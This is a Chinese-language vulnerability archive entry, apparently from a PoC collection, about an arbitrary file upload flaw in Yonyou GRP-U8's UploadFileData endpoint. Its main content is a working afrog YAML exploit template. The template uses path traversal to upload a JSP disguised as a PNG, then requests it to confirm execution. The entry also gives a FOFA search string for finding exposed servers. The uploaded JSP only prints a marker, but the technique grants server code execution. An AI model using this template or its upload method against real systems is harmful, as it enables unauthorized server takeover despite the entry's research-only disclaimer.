---
title: 'yonyou-grp-u8-uploadfiledata: 用友 GRP-U8 UploadFileData 任意文件上传'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 用友GRP-U8
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-grp-u8-uploadfiledata.yaml
biupoc_url: https://poc.biu.life/ti/qBl34Z6qfHQiwFhczKw8l5eZgMNq0hERKA6D-rh9Cop1gFu6qrqWmlW2BtJllTBZYchG_Z-qcFgf-JKLxr0eUfst1UIVhtvzZmm4MwQhYKoPqFFwc68JqhVDkL_8OrOq5K0
references:
- https://www.cnblogs.com/pursue-security/p/17685037.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E7%94%A8%E5%8F%8B-GRP-U8-UploadFileData-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://github.com/xanszZZ/YY_upfile
- https://blog.csdn.net/qq_36618918/article/details/135199744
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BGRP-U8-FileUpload%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
---

# yonyou-grp-u8-uploadfiledata: 用友 GRP-U8 UploadFileData 任意文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/qBl34Z6qfHQiwFhczKw8l5eZgMNq0hERKA6D-rh9Cop1gFu6qrqWmlW2BtJllTBZYchG_Z-qcFgf-JKLxr0eUfst1UIVhtvzZmm4MwQhYKoPqFFwc68JqhVDkL_8OrOq5K0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：用友GRP-U8
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

用友 GRP-U8 UploadFileData接口存在任意文件上传漏洞，攻击者通过漏洞可以获取服务器权限fofa: title="用友GRP-U8行政事业内控管理软件"

## PoC

```yaml
id: yonyou-grp-u8-uploadfiledata

info:
  name: 用友 GRP-U8 UploadFileData 任意文件上传
  author: zan8in
  severity: critical
  verified: true
  description: |
    用友 GRP-U8 UploadFileData接口存在任意文件上传漏洞，攻击者通过漏洞可以获取服务器权限
    fofa: title="用友GRP-U8行政事业内控管理软件"
  reference:
    - https://mp.weixin.qq.com/s/DZXFxLC7fFKbPUWrdyITag

set:
  randstr: randomLowercase(5)
  randbody: randomLowercase(28)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /UploadFileData?action=upload_file&&foldername=/..&filename=/{{randstr}}.jsp
      headers:
        DNT: 1
        Connection: close
        Upgrade-Insecure-Requests: 1
        Accept-Encoding: gzip
        Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
        Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
        Accept-Encoding: gzip, deflate
        Content-Type: multipart/form-data; boundary=WebKitFormBoundary{{rboundary}}
      body: "\
        --WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"file\"; filename=\"{{randstr}}.jsp\"\r\n\
        Content-Type: image/png\r\n\
        \r\n\
        <% out.println(\"Hello yongyouU8 {{randbody}}\");%>\r\n\
        --WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: response.status == 200 && response.body.bcontains(b'parent.showSucceedMsg();') && response.body.bcontains(b'parent.openWin.location.reload();')
  r1:
    request:
      method: GET
      path: /R9iPortal/{{randstr}}.jsp
    expression: response.status == 200 && response.body.bcontains(bytes(randbody))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_yonyou-grp-u8-uploadfiledata-用友-grp-u8-uploadfiledata-任意文件上传.yaml`](../../pocs/2025/2025_yonyou-grp-u8-uploadfiledata-用友-grp-u8-uploadfiledata-任意文件上传.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-grp-u8-uploadfiledata.yaml
- https://www.cnblogs.com/pursue-security/p/17685037.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E7%94%A8%E5%8F%8B-GRP-U8-UploadFileData-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://github.com/xanszZZ/YY_upfile
- https://blog.csdn.net/qq_36618918/article/details/135199744
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BGRP-U8-FileUpload%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
